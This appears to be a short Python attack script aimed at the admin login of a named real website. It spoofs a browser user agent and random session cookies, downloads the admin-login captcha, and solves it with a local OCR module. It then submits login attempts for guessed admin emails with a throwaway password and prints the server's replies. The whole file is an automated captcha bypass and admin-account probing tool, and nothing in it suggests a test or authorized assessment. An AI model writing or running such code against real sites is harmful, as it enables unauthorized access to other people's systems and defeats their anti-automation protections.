import requests,random,string,time,os,sys
sys.path.insert(0,os.path.dirname(os.path.abspath(__file__)))
import ocr3
BASE="https://zhiliuai.org"; UA="Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
def sid(): return ''.join(random.choice(string.ascii_lowercase+string.digits) for _ in range(26))
for email in ["admin@zhiliuai.org","root@zhiliuai.org","x@x.com"]:
    s=sid(); h={"cookie":f"ACG-SHOP={s}","referer":BASE+"/admin/authentication/login","user-agent":UA}
    r=requests.get(BASE+"/user/captcha/image?action=adminLogin",headers=h,timeout=25)
    print("cap",email,r.status_code,len(r.content),r.content[:8],flush=True)
    if r.content[:8]!=b'\x89PNG\r\n\x1a\n': continue
    open("c.png","wb").write(r.content); code,_=ocr3.read("c.png"); print("ocr",code,flush=True)
    h2=dict(h); h2["origin"]=BASE
    r2=requests.post(BASE+"/admin/api/authentication/login",data={"email":email,"password":"x","captcha":code},headers=h2,timeout=25)
    print("login",email,r2.status_code,r2.text[:150],flush=True)
    time.sleep(1)
